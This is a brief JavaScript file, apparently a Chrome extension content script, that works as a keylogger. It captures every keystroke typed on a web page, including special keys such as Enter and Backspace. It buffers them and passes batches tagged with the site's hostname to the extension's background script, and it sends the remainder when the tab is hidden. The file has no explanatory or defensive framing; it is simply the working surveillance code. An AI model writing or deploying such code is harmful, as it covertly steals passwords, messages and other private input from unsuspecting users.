let buffer = "";

document.addEventListener("keydown", (e) => {
  let key = e.key;
  if (key === "Shift" || key === "Control" || key === "Alt" || key === "Meta") return;
  if (key === "Enter") key = "[ENTER]";
  if (key === "Backspace") key = "[BKSP]";
  if (key === " ") key = " ";
  if (key.length > 1) key = "[" + key.toUpperCase() + "]";

  buffer += key;

  if (buffer.length >= 50) {
    chrome.runtime.sendMessage({ type: "keys", data: buffer, url: location.hostname });
    buffer = "";
  }
});

// Flush remaining buffer when page is hidden
document.addEventListener("visibilitychange", () => {
  if (document.hidden && buffer.length > 0) {
    chrome.runtime.sendMessage({ type: "keys", data: buffer, url: location.hostname });
    buffer = "";
  }
});
